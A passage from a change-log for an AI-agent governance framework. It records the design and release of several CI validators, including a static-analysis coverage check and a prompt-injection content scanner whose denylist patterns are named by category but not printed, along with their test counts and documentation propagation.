  *Bootstrap Complete* criteria extended from 4 validators to the full 14-validator
  chain plus the CI-wired clause, matching the `AGENTS.md` Build-and-Test run-order
  exactly. The audit-time scope named four (`companions`, `doc-references`,
  `catalog-counts`, `list-completeness`); the implementation extends to all 14 so
  the criteria don't re-drift each time a Wave-5-class validator lands. A new
  paragraph notes that the chain is the same chain CI runs on every commit and
  that new validators propagate via the structural-enforcement companion-rule.
- **4.8 (Refresh #1 L-c)** — Four agent-pack READMEs without an explicit Status
  declaration (`agents/base/`, `agents/claude-code/`, `agents/generic-llm/`,
  `agents/openclaw/`) gained `Status: stable as of v0.5.0` lines, parallel in
  shape and position to the existing R&D-status declarations on the four newer
  packs (`codex-cli`, `copilot-cli`, `cursor`, `gemini-cli`). Each line names *why*
  the pack is stable rather than just asserting it — base defines the cross-agent
  contract; claude-code is the reference adapter; generic-llm has a deliberately
  minimal surface; openclaw tracks the production OpenClaw agent.
- **4.10 (Refresh #1 L-f)** — `platform/bootstrap/link-skills.sh --help` no longer
  prints the SPDX header (copyright/license/part-of lines) before the usage doc.
  The `print_usage()` heredoc extractor gained a `grep -v` filter that drops
  SPDX-prefix lines from the extracted block, leaving the help output to start
  cleanly at the script-description line. The filter is pattern-based rather than
  line-position-based so future SPDX-header shape changes don't reintroduce drift.

**Why the bundle shape:** roadmap §7 explicitly invites bundling
("Each item is independent; ship as bandwidth allows"). The three items here
share a single companion-rule (this change-log entry) and a single CI cycle;
shipping them separately would triple the overhead with no review benefit. The
deferred items (4.7 / 4.9 / 4.11) need Refresh #1 finding-text that is no longer
in-tree and will land in a follow-up once recovered or reasoned-out.

**Out of scope (deferred to follow-up Wave 4 PRs):**

- 4.1 `examples/README.md` refresh (~3 hours)
- 4.2 module-README standardization (~half day; flagged time-sensitive)
- 4.5 governance-doc banners (~30 min)
- 4.6 `validators/README.md` user-first rewrite (~half day)
- 4.7 `TOOLS.md` review (needs Refresh #1 text)
- 4.9 change-log 2026-05-24 cell shape (needs Refresh #1 text)
- 4.11 `AGENTS.md` First-Session step 2 wording (needs Refresh #1 text)

Wave 4 status after this PR: 3 of 11 sub-PRs closed (4.3 closed earlier; this PR
closes 4.4 + 4.8 + 4.10).

---

## Wave 5.4 Implementation — `management/security-static-analysis` + `validate-sast-coverage.sh`

Implements PRD-0016 — Security Static Analysis Module. Closes Wave 5.4
of execution-roadmap §8 and ADR-0017 §16 priority 5. Half-enforces
safety-security-sweep §11 (*the largest mission-relative gap in the
entire safety sweep*).

**What shipped:** 14th validator (`validate-sast-coverage.sh`) and
the first new module of the Wave 5 sprint —
`platform/profiles/management/security-static-analysis/` with
`module.yaml` + `README.md`. Required-artifact template at
`platform/templates/security/sast-coverage.md`. The validator is
opt-in: when the module is not active in the consumer's manifest, it
exits 0 with a "module inactive — skipping" message; when active, it
reads `docs/security/sast-coverage.md`, parses YAML frontmatter, and
asserts `tool:` is from the recommended set (semgrep, codeql, bandit,
gosec, eslint-plugin-security, snyk-code), `scanPaths:` is a
non-empty list, `severityThreshold:` is a non-empty string.
`--scan-file <path>` test-seam mode per PRD-0016 FR-S03 — adopted at
design pass time per `feedback-validator-test-seam-pattern`.

**OPP-0035 status flipped `exploring` → `accepted`** in the same
commit; PRD-0016 status flipped `Proposed` → `Accepted`;
`docs/README.md` PRD + OPP tables updated; `candidates.md` entry
updated.

**Predict-clean absorption mechanism confirmed.** The harness does
not activate the new module; the validator's no-op-pass path is
what the harness's own CI exercises. **Fourth predict-clean Wave in
a row** — Wave 5.3 (strict BLOCK), Wave 5.5 (WARN posture +
diff-based), Wave 5.2 (strict BLOCK with denylist scan), Wave 5.4
(no-op via opt-in gating). The mechanism is decoupled from the
posture choice; the gating-as-mechanism shape is a new variant.

**First explicit Half-enforced claim shipped end-to-end.** PRD-0016
§10 C-SAST-S1 is the first PRD claim classified as Half-enforced.
The shipped module makes good on the classification: the harness
validates the contract declaration (sast-coverage.md is well-formed
with a recommended-set tool, scan paths, threshold); consumer CI
runs the SAST tool and gates on findings. Neither half alone is
sufficient; both halves are explicitly named in the design contract,
the module README, and the validator help text.

**Catalog count bumps:**

- Validators: 13 → 14 across 8 documented sites
  (`README.md` mermaid + table + word-form prose × 2;
  `docs/architecture/diagrams.md` mermaid;
  `platform/reference/how-to-read.md` prose + ASCII diagram;
  `docs/_assets/cover-back.svg`; plus the kernel `validators:` list,
  `harness-governance/SKILL.md` chain + signature notes,
  `validators/README.md` script table + usage example, AGENTS.md
  run-order, `.github/workflows/harness.yml`,
  `platform/templates/ci/github-actions.yml`,
  `platform/templates/ci/gitlab-ci.yml`).
- Profile modules: 35 → 36 (the new
  `management/security-static-analysis`). Also surfaces a +1 bump
  for `modules_all` (44 → 45).
- Templates: 62 → 63 (the new `templates/security/sast-coverage.md`).
  A new template subdirectory `templates/security/` was added to
  `platform/templates/README.md` between the Standards and
  Architecture-and-Operations sections.
- `SUMMARY.md` Management catalog gains a row.
- `harness-onboarding/SKILL.md` Management catalog gains a row.
- `discovery-to-composition.md` Step 6 rubric gains a row.

**Test coverage:** 6 new tests in `TestValidateSastCoverage` covering
(a) harness dogfood — module-inactive no-op path, (b) every fixture
fires per its FIXTURE_EXPECTATIONS contract, (c) unknown-tool surface
includes the full recommended-set, (d) `--scan-file` missing path
exit-2, (e) `--scan-file` missing argument exit-2, (f) missing
manifest exit-2. Plus 2 dynamic help-flag tests via VALIDATOR_SCRIPTS.
7 fixtures in `platform/validators/test/fixtures/sast-coverage/`:
valid + 6 failure-mode demonstrations. Total integration test suite:
129 runs / 511 assertions / 0 failures.

**Companion-rule satisfier:** this entry IS the knowledge-capture
cycle satisfier for the OPP-0035 + PRD-0016 status flips, the kernel
`validators:` edit, and the new module.yaml addition per PRD-0004.
The paired distillation observation in
`docs/knowledge/shared-observations.md` names a fresh design-pressure
distinction surfaced by Wave 5.4 — *opt-in-module-activation gating
as a new absorption-mechanism variant* (the validator's "module
inactive — skipping" path is structurally distinct from
predict-clean dogfood scans).

**Roadmap delta:** Wave 5.4 closes; Wave 5 sprint complete. Sixth
Asserted-only safety item (sweep §11) gains a Half-enforced closure
path. Remaining items: §3 V3 (supply-chain, out-of-genre), §3 V5
(consumer-runtime tampering, out-of-genre), claim 13 (kernel-doctrine
override, by-design honor-code), claim 15 (second-human Harness Ready,
by-design honor-code), claim 18 (stripped-context module text,
by-design honor-code). Only V3 + V5 are genuine residual gaps.

---

## Wave 5.4 PRD — Security Static Analysis Module (PRD-0016, design-only)

Filed PRD-0016 as the design pass for OPP-0035 — the
`management/security-static-analysis` opt-in overlay module per Wave 5.4
of execution-roadmap §8 and ADR-0017 §16 priority 5. **Design-only PR
per operating principle §9 (Split Design from Implementation).** The
implementing PR (Wave 5.4 impl) will ship the module scaffolding +
required-artifact template + `validate-sast-coverage.sh` + the standard
catalog-propagation set.

**Why a PRD pass (not a half-day-no-PRD direct ship):** Wave 5.4 fails
the half-day-no-PRD preconditions per `feedback-opp-to-implementation-no-prd`.
OPP-0035 has unresolved design decisions exceeding half-day scope —
tool-selection-per-stack semantics (Q1 Bias resolved here as "list 2–3
per stack with explicit pick-one guidance"), required-artifact structure
(Q2 Bias resolved as YAML frontmatter declaring `tool:`/`scanPaths:`/
`severityThreshold:`), companion-rule trigger-paths defaults (Q3 Bias
held at `src/`/`lib/`/`app/`), v1a/v1b scope-reduction option (Risk 6
resolved here as "full v1 ships module + validator; SAST-report-content
inspection and CI-workflow cross-validation are v2"). PRD-0015's
precedent two PRs ago (PR #81) is the immediate model.

**§10 Claim Classification block included** per the PR #81 precedent.
This is the second PRD authored under §10. C-SAST-S1 is the first
*explicitly-Half-enforced* claim categorization the project has shipped
— the opt-in module shape requires consumer-CI cooperation for
end-to-end enforcement, and §10 gives a vocabulary for naming that
partial state honestly rather than overclaiming.

**OPP-0035 status flipped `proposed` → `exploring`** in the same
commit per OPP-0037 / §10 precedent. The OPP gains an explicit
"Promotion candidate" line citing PRD-0016.

**Module precedent followed:** `management/eval-gated-testing`
(PRD-0009) is the immediate sibling-shape precedent for opt-in
management overlays. The PRD names this directly so reviewers don't
have to triangulate the module archetype.

**Scope reduction option (OPP-0035 Risk 6) resolved.** The v1a/v1b
split the OPP invited (artifact-and-companion-rule v1a, +CI integration
v1b) is collapsed here: v1 ships **both** the module *and* the
validator script. ADR-0017 line 150 explicitly names both. The
deferred items (SAST-report content inspection, CI workflow
cross-validation, tool-version pinning) are v2 candidates with
documented bias positions but no commitment.

**Predict-clean absorption mechanism** per
`feedback-validator-absorption-mechanisms`: the harness's own CI run
exercises the validator's *module-inactive path* (the harness does
not activate `management/security-static-analysis`). Zero harness-side
fix-up items predicted. Fourth predict-clean Wave in a row (Wave 5.3,
Wave 5.5, Wave 5.2, Wave 5.4 PRD's stated mechanism).

**Test-seam pattern adopted proactively** per
`feedback-validator-test-seam-pattern`. FR-S03 names `--scan-file
<path>` as a Should-Have, citing the thrice-evidenced platform-root-fixed
validator constraint. The Wave 5.2 implementation reconciliation
recommended this; PRD-0016 incorporates it at design pass time.

**Companion-rule satisfier:** this entry IS the knowledge-capture cycle
satisfier for the OPP-0035 module.yaml-class edit (status flip +
Promotion candidate annotation) and for the PRD addition itself per
PRD-0004. A paired distillation observation in
`docs/knowledge/shared-observations.md` names a fresh design-pressure
distinction surfaced by PRD-0016 — *the first new opt-in module of
the Wave 5 sprint* (prior Waves added validators against existing
modules; Wave 5.4 adds a new module + validator pair).

**Roadmap delta:** Wave 5.4 design pass closes; the implementing PR
is next. Sixth Asserted-only safety item from the sweep §2 will
remain Half-enforced after Wave 5.4 impl (C-SAST-S1: opt-in posture,
consumer-CI honors), leaving §3 V3 (supply-chain) + §3 V5 (consumer-
runtime tampering) + claim 13 (kernel-doctrine override) + claim 15
(second-human Harness Ready) + claim 18 (stripped-context module
text) as remaining Asserted-only items after the sprint. Three of
those are out-of-genre or by-design honor-code; only V3 + V5 are
genuine residual gaps.

---

## Wave 5.2 Implementation — `validate-skill-content.sh` + adversarial corpus

Implements PRD-0015 — Skill Content Safety Validator. Closes Wave 5.2
of execution-roadmap §8 and safety-security-sweep §3 red-team vectors
V1, V2, V4 (partial), V6. Cited under [ADR-0017](../adr/ADR-0017-safety-hardening-roadmap.md).

**What shipped:** 13th validator (`validate-skill-content.sh`) — a
Bash + Ruby content scanner. Across active modules, scans `module.yaml`
description-class fields (`description`, `summary`, `reviewGates[]`,
`companionRules[].humanReview`), SKILL.md bodies referenced via
`recommendedSkills[]`, and markdown files referenced via
`compiledFragments[]`. Hard-fails on any unexempted match against the
v1 denylist (10 patterns covering P01–P10 per PRD-0015 Technical
Constraints). `.skill-content-ignore` exemption file (line-regex
format mirroring `.knowledge-redaction-ignore`). 3-state exit per
established convention.

**Adversarial-corpus seed at `platform/validators/test/fixtures/adversarial/`** —
10 single-line fixtures, one per v1 denylist pattern, with README
documenting the append-only discipline. Test suite (7 cases) asserts:
every pattern ID has a fixture; every fixture fires via `--scan-file`;
clean input via `--scan-file` passes; missing path / missing argument
both exit 2; missing manifest exits 2; dogfood pass against harness's
own active-module surface.

**Predict-clean prediction held.** PRD-0015 predicted the harness's
own authored prose passes the v1 denylist. Outcome: **51 sources
scanned, zero hits** — the prediction held verbatim. Third
predict-clean validator in a row (Wave 5.3, Wave 5.5 via WARN posture,
Wave 5.2 via strict BLOCK posture). The convergence trajectory
continues: Wave 1 → 6, Wave 5.1 → 4, Wave 5.3 → 0, Wave 5.5 → 0,
Wave 5.2 impl → 0.

**Implementation Reconciliation — `--scan-file` mode addition.** The
implementation added a small `--scan-file <path>` mode to the
validator that wasn't in PRD-0015's Must-Have FRs. This is a **test
seam** (additive ergonomic, not contract change): the §10 Claim
Classification block in PRD-0015 still holds verbatim; the seven
Must-Have FRs all hold; only the implementation surface gained a
direct-content-test mode that the platform-root-fixed validator
pattern needed for fixture-firing tests. A substantive distillation
observation (`[[test-seams-are-not-section-10-deviations]]`) in
`shared-observations.md` carves this category out as a recognized
programming-discipline distinction that future PRs shouldn't flag as
drift. **PR-level minor field-name reconciliation:** PRD-0015 FR-001
referenced "skills list" but the actual module.yaml field is
`recommendedSkills`; the implementation uses the correct field name
matching kernel/base/module.yaml's existing usage.

**Companion-rule analysis.** Kernel/base rule fires (this PR touches
`.github/workflows/harness.yml` + `AGENTS.md`) — satisfied by this
change-log entry. Knowledge-capture cycle-end fires on
kernel/base/module.yaml validators-list edit — satisfied by the
substantive distillation observation in `shared-observations.md`.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Shipped `validate-skill-content.sh` (13th validator). v1 denylist scanner (10 patterns: prompt-injection + tier-bypass + role-prompt headers + zero-width chars + bidi marks). `.skill-content-ignore` exemption file. 10-fixture adversarial corpus with README. 7-case test class. `--scan-file` test-seam mode added during implementation. Wired into harness CI, consumer CI templates (GitHub + GitLab), `AGENTS.md`, `harness-governance/SKILL.md` (chain + signature notes), `validators/README.md` (table + recipe), root `README.md` (table + mermaid + prose count). Bumped catalog count 12 → 13 across 5 documented sites. Predict-clean absorption confirmed: 51 sources scanned, zero hits. | Wave 5.2 of execution-roadmap §8; PRD-0015 / OPP-0033; safety-security-sweep §3 V1/V2/V4-partial/V6 | ADR-0017 (multi-PR shelter); PRD-0015 (design contract) |

---

## Wave 5.2 PRD — Skill Content Safety Validator (PRD-0015, design-only)

Files PRD-0015 to specify the v1 design contract for
`validate-skill-content.sh` — the Wave 5.2 content-safety validator
under ADR-0017. Promotes OPP-0033 from `proposed` to `exploring` in
the same commit per the same workflow OPP-0037 used (cross-link via
the OPP body's PRD-0015 callout).

**Why a PRD pass (not direct implementation per the
half-day-no-PRD pattern).** Per `feedback-opp-to-implementation-no-prd`:
the pattern applies to OPPs with **half-day scope + all Open
Questions resolved with explicit Bias answers**. OPP-0033 fails
both preconditions: (1) the scope includes a denylist-seed corpus
design, an exemption-file format decision, and an adversarial-corpus
fixture plan — all are PRD-level decisions, not half-day
implementation details; (2) Open Questions 1 (deny-list completeness
is permanent), 3 (per-file-type scope), and 4 (performance budget)
need explicit design-time codification, not just biases.
The PRD codifies them as FRs.

**What shipped:** PRD-0015 (~370 lines) covering: Cross-references
(OPP-0033, ADR-0017, §9/§10 operating principles, prior PRDs that
compose), Overview + Goals/Non-Goals, **a `## §10 Claim Classification`
block** naming each load-bearing claim being converted (C-V1 / C-V2
/ C-V4 / C-V6) plus claims explicitly NOT converted (V3/V5/V7–V10)
plus Half-enforced fallback (C-V4 partial), User Stories from four
personas, **7 Must-Have FRs** (scanned-fields set, denylist patterns,
BLOCK posture, exemption format, adversarial-corpus suite,
propagation, dogfood-pass), 2 Should-Have FRs (suggested-fix hint,
performance budget), 4 Out-of-Scope features with revisit triggers,
Implementation Deferral table (tier-vocabulary lockfile, runtime
classification, auto-strip, corpus expansion), Technical Constraints
(Bash 3.2, shellcheck, 3-state exit) + **v1 seed denylist of 10
patterns** with explicit source citations, CI/CD Gates, Success
Metrics, Open Questions (3 implementation-level only — design-level
all resolved).

**§10 self-application demonstrated at design-time.** This is the
first PRD authored after §10 codification. The PRD's `## §10 Claim
Classification` block is the design-time analog of Wave 2b's
audit-time classification — every load-bearing claim is enumerated
and triaged before the implementing PR can drift. A distillation
observation in `shared-observations.md` captures the design-time
extension of §10 (`[[§10-prd-claim-classification-block]]`) as a
load-bearing PRD structural addition. Implementation-level follow-up
named: update `platform/templates/product/prd.md` to add an optional
§10 Claim Classification section.

**OPP-0033 status flipped `proposed` → `exploring` in same commit**
following the OPP-0037 precedent (PR #79). The OPP body gained a
callout box pointing to PRD-0015 as the promotion. `docs/README.md`
OPP table and `docs/opportunities/candidates.md` updated to reflect
the status change.

**Companion-rule analysis.** Kernel/base rule does NOT fire (this
PR touches no HARNESS/AGENTS/CLAUDE/.github/CODEOWNERS/workflows/scripts
surface). Knowledge-capture cycle-end fires on both the PRD creation
and the OPP edit — satisfied by the substantive distillation
observation in `shared-observations.md`.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Filed PRD-0015 (design-only) specifying v1 contract for `validate-skill-content.sh`. Promoted OPP-0033 from `proposed` → `exploring`. Propagated to `docs/README.md` PRD table + OPP status; `SUMMARY.md`; `docs/opportunities/candidates.md`. Substantive observation appended to `shared-observations.md` capturing the design-time §10 application as a load-bearing PRD structural addition. | ADR-0017 Wave 5.2; safety-security-sweep §3 (red-team V1/V2/V4/V6); OPP-0033 (now exploring) | ADR-0017 (multi-PR shelter); PRD-0015 (design contract — the implementing PR cites this PRD) |

---

## §10 — Classify Claims Before Enforcing Them (operating-principles promotion)

Implements [OPP-0037](../opportunities/OPP-0037-classify-before-enforcing-as-operating-principle.md)
by adding a new §10 to `docs/operating-principles.md`. Promotes the
[[claim-vs-enforcement-classification]] meta-pattern from the
four-instance observation chain in `shared-observations.md` to durable
project doctrine. Mirrors §9's "First applied" structure with the four
cited instances (refresh-2 audit, Wave 2b safety sweep, Wave 5.1
mechanizing-doctrine, Wave 5.5 posture-design).

**What shipped:**

- §10 added to `docs/operating-principles.md` after §9, with five
  explanatory bullets (the three buckets, the classification-is-audit
  framing, the reusability claim), a "First applied" paragraph
  citing the four instances, and a closing prompt mirroring §9's
  prompt shape.
- OPP-0037 status flipped `proposed` → `exploring` in the same
  commit per the OPP's own Risk 6 bias. Disposition + Promotion
  fields populated with implementation outcome. `docs/README.md`
  OPP table and `docs/opportunities/candidates.md` updated to
  reflect the status change.
- File header updated to record the §10 promotion event with
  cross-reference to the §9 precedent.

**No PRD pass — per OPP-0037 Risk 6 + `feedback-opp-to-implementation-no-prd`.**
Third consecutive Wave-shaped PR shipping under this discipline (Wave 5.3,
Wave 5.5, now §10 impl). The OPP-0037 design contract was load-bearing
end-to-end; six Open Questions all resolved per stated Bias positions; no
PRD intermediate needed.

**Knowledge-capture cycle-end satisfied in-commit by the §10 edit
itself.** The OPP-0037 status flip + Disposition population are
knowledge-capture triggers; per PRD-0004 the satisfier set is
"shared-observations OR operating-principles entry." The §10 promotion
IS the operating-principles entry — same commit, no separate
distillation observation needed. The prior PR #79 already wrote the
workflow-shape observation in shared-observations; the §10 edit
*materializes* what that observation predicted would land here.

**Companion rules.** The kernel/base rule does NOT fire (this PR
touches no HARNESS / AGENTS / CLAUDE / `.github/CODEOWNERS` /
`.github/workflows/` / `scripts/` surface). Only knowledge-capture
cycle-end fires — satisfied by the operating-principles edit.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Added §10 "Classify Claims Before Enforcing Them" to `docs/operating-principles.md`. Flipped OPP-0037 status `proposed` → `exploring`; populated Disposition + Promotion. Propagated status change to `docs/README.md` OPP table + `docs/opportunities/candidates.md`. Updated file header to record §10 promotion event. | OPP-0037 (design contract); §9 three-instance bar promotion precedent | n/a — operating-principle codification; OPP-0037 is the design contract |

---

## OPP-0037 — Classify-Before-Enforcing as Operating Principle (design-only)

Files OPP-0037 to promote the [[claim-vs-enforcement-classification]]
meta-pattern from `docs/knowledge/shared-observations.md` to a new §10
operating principle. Four documented instances (refresh-2 audit, Wave
2b safety sweep, Wave 5.1 mechanizing-doctrine, Wave 5.5
posture-design) exceed the §9 three-instance bar by one. Not anchored
under ADR-0017 — this is doctrine codification, not a Wave 5 safety
item.

**Design-only per §9.** The OPP captures the design contract (the
provisional principle wording, the section placement choice, the
cadence claim, the auto-harness self-application framing). The
implementation — the actual edit adding §10 to
`docs/operating-principles.md` — ships in a follow-up PR. This is the
first time §9's design-vs-implementation split has been applied to a
*promotion* (not a new doctrine surface) and the first time §9 has
been applied to its own codification cousin.

**No PRD pass.** Per `feedback-opp-to-implementation-no-prd`, the
OPP's half-day scope and resolved Open Questions (six, all with
explicit Bias answers) make it eligible for direct implementation
without a PRD intermediate. The implementation PR will cite OPP-0037
as the design contract.

**Substantive observation appended.** The OPP creation triggers the
knowledge-capture cycle-end rule. The new
`shared-observations.md` entry captures the *promotion-workflow shape*
that emerges from combining §9 design-only with the
half-day-direct-implementation pattern — neither of which prior
observations addressed in combination. The entry self-witnesses that
the §9 three-instance bar is now load-bearing project discipline, not
transcribed lore.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Filed OPP-0037 (design-only) promoting [[claim-vs-enforcement-classification]] to a new §10 operating principle. Propagated to `docs/README.md` OPP table, `SUMMARY.md`, `docs/opportunities/candidates.md` (new "Doctrine codification" cluster). Substantive observation appended to `shared-observations.md` capturing the promotion-workflow shape (§9 design-only + `feedback-opp-to-implementation-no-prd`). | §9 three-instance bar exceeded (four instances documented); Wave 5.5 distillation's closing recommendation to file the promotion OPP | n/a — doctrine codification, not anchored under ADR-0017; the implementation PR will cite OPP-0037 directly |

---

## Wave 5.5 — Knowledge-Redaction + CODEOWNERS (`validate-knowledge-redaction.sh`, OPP-0036)

Implements OPP-0036 — Knowledge-Redaction Validator + CODEOWNERS guard.
Closes Wave 5.5 of execution-roadmap §8 and the cross-pollination /
upstream-propagation findings from safety-security-sweep §8 + §9 (the
four reverse-direction propagation pathways the framework's
cycle-end-distillation rule creates by design). Cited under
[ADR-0017](../adr/ADR-0017-safety-hardening-roadmap.md).

**What shipped:** 12th validator (`validate-knowledge-redaction.sh`) —
diff-based scan of new lines added to
`docs/knowledge/shared-observations.md` and
`docs/operating-principles.md` against a built-in denylist of
consumer-name patterns (Tula, OpenEMR, YouBase, municipal-brain,
toast-mcp). `.knowledge-redaction-ignore` file exempts specific lines.
**Default posture: WARN** (surfaces hits on stderr but exits 0;
reviewers eyeball in CI logs). `--block` flag escalates to hard fail
(v2 posture per OPP-0036). Plus CODEOWNERS entries for
`/docs/knowledge/` and `/docs/operating-principles.md` routing review
through the maintainer.

**No fixing commit needed (second wave in a row).** Per OPP-0036
design, the WARN posture means the validator never fails CI on first
run; the 50+ historical consumer-citations in shared-observations.md
are *existing lines* (not new), so diff-based scanning doesn't flag
them. This is the convergence-signal pattern documented in the Wave
5.3 distillation observation continuing to hold — but with a different
mechanism than Wave 5.3's "OPP prediction confirmed" route. Wave 5.5
trades convergence for *posture-design discipline*: the validator's
warn-not-block default lets the framework absorb the discipline
gradually rather than break-on-existing-state.

**No PRD pass.** Per the `feedback-opp-to-implementation-no-prd`
pattern established in Wave 5.3, OPP-0036's half-day scope and
resolved Open Questions made the OPP itself the design contract. The
implementing PR cites OPP-0036 + ADR-0017; this change-log entry
records the no-PRD rationale.

**CI wiring carries a `pull_request` gate.** Unlike trust-tier and
sensitive-paths (which always run), knowledge-redaction only runs on
PR events because it requires a base ref to diff against. On
push-to-main events the validator would exit 0 cleanly with an
info message — but skipping the CI step entirely on non-PR events is
cleaner and faster.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Shipped `validate-knowledge-redaction.sh` (12th validator). Diff-based denylist scan; WARN posture by default; `--block` flag for v2. `.knowledge-redaction-ignore` exemption file. Added explicit CODEOWNERS rules for `/docs/knowledge/` and `/docs/operating-principles.md`. Wired into harness CI (PR-only step), consumer CI templates, `AGENTS.md`, `harness-governance/SKILL.md`, `validators/README.md`, root `README.md` validators table, `kernel/base/module.yaml` validators list. Bumped catalog count 11 → 12 across 7 documented sites. 7-case integration test class with inline-mktmpdir git fixtures. | Wave 5.5 of execution-roadmap §8; OPP-0036; safety-security-sweep §8 (cross-pollination) + §9 (upstream-propagation pathways 1–4) | ADR-0017 (multi-PR shelter); OPP-0036 (design contract — no PRD pass; half-day scope per OPP, mirroring Wave 5.3 precedent) |

---

## Wave 5.3 — Sensitive-Paths Coverage (`validate-sensitive-paths.sh`, OPP-0034)

Implements OPP-0034 — Sensitive-Paths Overlap Validator. Closes Wave 5.3
of execution-roadmap §8 and Asserted-only claim 12 from safety-security-
sweep §2. Closes the doc-code-alignment gap §7 flagged: `sensitivePaths`
was sold-as-policy in README but never-checked-in-code (zero validators
read the field). Cited under [ADR-0017](../adr/ADR-0017-safety-hardening-roadmap.md).

**What shipped:** 11th validator (`validate-sensitive-paths.sh`) — across
all active modules, asserts every `sensitivePaths` regex pattern is
overlapped by at least one `companionRules.triggerPaths` regex on some
active module. Uses a pragmatic 3-tier overlap check (literal equality
→ trigger contains sensitive → sensitive contains trigger). Cross-module
coverage allowed. CI wiring (harness + consumer templates). Catalog
count bumped 10 → 11 across 7 documented sites. README validators table
gained two missing rows (`validate-trust-tier.sh` from Wave 5.1 drift +
`validate-sensitive-paths.sh` new).

**No fixing commit needed.** Per OPP-0034 Risk 3 prediction ("the
kernel's existing declarations all pass"), the harness's own state
passes the new check on first run — all 11 active sensitive-path
patterns are covered by some active module's companion-rule triggerPaths.
The prediction held; Wave 5.3 is the first Wave 5 implementation that
ships *without* a fixing commit, confirming the framework's structural
enforcement is trending toward coherence as more validators land.

**Wave 5.1 README drift fixed incidentally.** While editing the README
validators table to add the new row, noticed `validate-trust-tier.sh`
itself was missing from the table — Wave 5.1 docs/README.md was updated
but the root README.md validators table was not. Closed in this PR as
drive-by alignment.

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-28 | Shipped `validate-sensitive-paths.sh` (11th validator). Pragmatic 3-tier overlap check. Wired into `.github/workflows/harness.yml`, consumer CI templates, `AGENTS.md` recommended-run-order, `harness-governance/SKILL.md` validator chain + signature notes, `validators/README.md` script table. Bumped catalog count 10 → 11 across 7 documented sites. README validators table gained two rows (`validate-trust-tier.sh` Wave 5.1 drift + `validate-sensitive-paths.sh` new). Integration test (dogfood pattern). | Wave 5.3 of execution-roadmap §8; OPP-0034; safety-security-sweep §2 claim 12 (Asserted-only → Enforced) | ADR-0017 (multi-PR shelter); OPP-0034 (design contract — no PRD pass; half-day scope per OPP) |

---

## Wave 5.1 — Trust-Tier Enforcement (`validate-trust-tier.sh`, PRD-0006)

Implements PRD-0006 — Trust-Tier Enforcement. Closes Wave 5.1 of
execution-roadmap §8 and Asserted-only claims 10–11 from
safety-security-sweep §2 (no self-elevation; tier-ceiling fixed). The
framework's centerpiece safety contract converts from honor-code to
PR-boundary code-check. Cited under [ADR-0017](../adr/ADR-0017-safety-hardening-roadmap.md).

**What shipped:** `validate-trust-tier.sh` (10th validator), additive
schema fields `tier` + `maxTier` on `module.yaml`, dogfood declarations
on all 9 active modules, CI wiring (harness + consumer CI templates),
`harness-governance` SKILL.md updates, trust-model.md "Partial Machine
Enforcement" rewrite, threat-model A5 mitigation update.

**Implementation reconciliation — PRD-0006 FR-003 vs FR-005:** The PRD's
two FRs were internally inconsistent for the kernel module. FR-003's
strict "declared >= inferred" rule, combined with the FR-002 inference
table (`^.github/workflows/` → tier 4, `^platform/core/kernel/` → tier 5),
makes the kernel's `sensitivePaths` (which include `^.github/workflows/`
and `^scripts/`) infer tier 5. FR-005's descriptor "kernel/base — Tier 0
(read-only doctrine)" therefore cannot stand under the strict rule
without breaking validation. Resolution adopted: kernel declared tier 5
with rationale, reinterpreting FR-005's "Tier 0" as describing the
*doctrine surface* (kernel content is read-only) while declared tier
reflects the *governance surface* (highest tier of work the kernel
governs). The cascade — agent maxTier values needing to be raised from
the PRD-named 3/4 to 5 (since kernel = 5 floor), and the criticality
cross-check needing relaxation for `maturity: platform` projects — was
all resolved consistently. Captured as a substantive distillation
observation in `docs/knowledge/shared-observations.md` (this PR).

| Date | Change | Closes | ADR |
| ---- | ------ | ------ | --- |
| 2026-05-27 | Shipped `validate-trust-tier.sh` (10th validator). Added optional `tier` + `maxTier` schema fields to `module.yaml`. Declared tiers on all 9 active modules (kernel = 5 + rationale; mgmt = 2; delivery = 0; agents = tier 2 + maxTier 5). Wired into `.github/workflows/harness.yml`, consumer CI templates (`github-actions.yml`, `gitlab-ci.yml`), `AGENTS.md` recommended-run-order, `harness-governance/SKILL.md` validator chain + signature notes, `validators/README.md` script table. Bumped catalog count 9 → 10 across 7 documented sites (`README.md` ×3, `how-to-read.md` ×2, `diagrams.md`, `cover-back.svg`). Trust-model.md "Enforcement Today" section rewritten from "Honor Code" to "Partial Machine Enforcement (v1)" with explicit what-is-enforced / what-remains-honor-code split. Threat-model A5 mitigation updated. Integration test (dogfood pattern per PRD-0006 FR-003 implementation notes). | Wave 5.1 of execution-roadmap §8; PRD-0006; safety-security-sweep §2 claims 10–11 (Asserted-only → Enforced) | ADR-0017 (multi-PR shelter); PRD-0006 (implementation spec) |

---

## Wave 2b — Safety Hardening Roadmap (`ADR-0017` + 4 new OPPs)

Records the safety-roadmap decision the 2026-05-27 safety & security
sweep recommended: adopt the five-priority order from
`safety-security-sweep.md` § 16 ("If you do only five things") as the
framework's safety hardening track, with one additional priority
(knowledge-redaction) surfacing from § 8/§ 9 cross-pollination and
reverse-leakage findings. Authored as multi-PR companion-rule shelter
for Wave 5 (safety hardening) — mirroring the role ADR-0013 played for
documentation Phases 0–2 and ADR-0016 plays for Wave 6 IA migration.

Uses operating principle § 9 ("Split Design from Implementation") as the
second ADR-level application (first was ADR-0016): ships the priority
order + OPP queue at v1; defers per-OPP PRDs, validators, and module
construction to Wave 5 PRs sequenced 5.1 → 5.3 → 5.5 → 5.2 → 5.4 for
amortized-risk pattern establishment.

Files four new OPPs alongside the ADR (the "OPP queue" the safety sweep
named): OPP-0033 (`validate-skill-content.sh` content scanner; closes
red-team V1/V2/V4/V6), OPP-0034 (`validate-sensitive-paths.sh` overlap
check; closes claim 12), OPP-0035 (`management/security-static-analysis`
module; closes the §11 underhanded-code blind spot — largest mission-
relative gap in the entire sweep; filed as child of OPP-0020), OPP-0036
(`validate-knowledge-redaction.sh` + CODEOWNERS on `docs/knowledge/`;
closes §8 cross-pollination + §9 reverse-leakage pathways 1–4). Manual
catalog-row work: ADR-0017 row + 4 OPP rows in `docs/README.md` (Wave 1
validator-enforced); 4 OPP entries in `candidates.md` under a new
